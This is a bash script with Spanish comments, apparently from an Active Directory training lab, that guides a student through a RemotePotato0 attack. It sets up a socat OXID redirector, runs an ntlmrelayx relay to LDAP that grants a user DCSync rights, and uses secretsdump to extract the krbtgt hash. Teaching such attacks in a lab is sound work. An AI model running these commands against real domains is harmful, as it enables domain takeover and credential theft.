#!/usr/bin/env bash
# run-attack.sh  (Kali) -- pasos D y F del ejercicio RemotePotato0 (Tema 4.4).
# Uso: ./run-attack.sh <IP_WS01> [usuario] [contrasena]
WS01="${1:?IP de WS01}"; U="${2:-empleado1}"; P="${3:-Passw0rd1}"; DC=10.0.2.5
# --- comun a los scripts de Kali: ensena cada comando y pide Intro antes de ejecutarlo ---
paso() {  # paso <letra> <que hace> <comando>
  echo; echo "[$1] $2"; echo "    \$ $3"
  read -rp "    Intro para ejecutarlo, s para saltarlo, Ctrl+C para salir: " r
  [ "$r" = "s" ] || eval "$3"
}
otra_terminal() {  # otra_terminal <letra> <que hace> <comando>
  echo; echo "[$1] $2"; echo "    En OTRA terminal, y dejalo corriendo:"; echo "    \$ $3"
  read -rp "    Intro cuando este escuchando: " _
}
otra_terminal D1 "Redirector OXID: lo que llegue a nuestro 135 vuelve a WS01:9999 (donde escucha RemotePotato0)" \
  "sudo socat -v TCP-LISTEN:135,fork,reuseaddr TCP:$WS01:9999"
otra_terminal D2 "ntlmrelayx a LDAP: con la sesion del administrador, da DCSync a $U" \
  "sudo impacket-ntlmrelayx -t ldap://$DC --no-wcf-server --escalate-user $U"
echo; echo "[E] Ahora en WS01: run-ws01.ps1 (paso E). Espera en ntlmrelayx a 'Success! User $U now has Replication-Get-Changes-All'."
read -rp "    Intro cuando lo veas: " _
paso F "DCSync con $U: el hash de krbtgt" \
  "impacket-secretsdump 'corp.local/$U:$P@$DC' -just-dc-user krbtgt"
echo; echo "[R] En DC01: cleanup.ps1 (o vuelve a AD-44)"
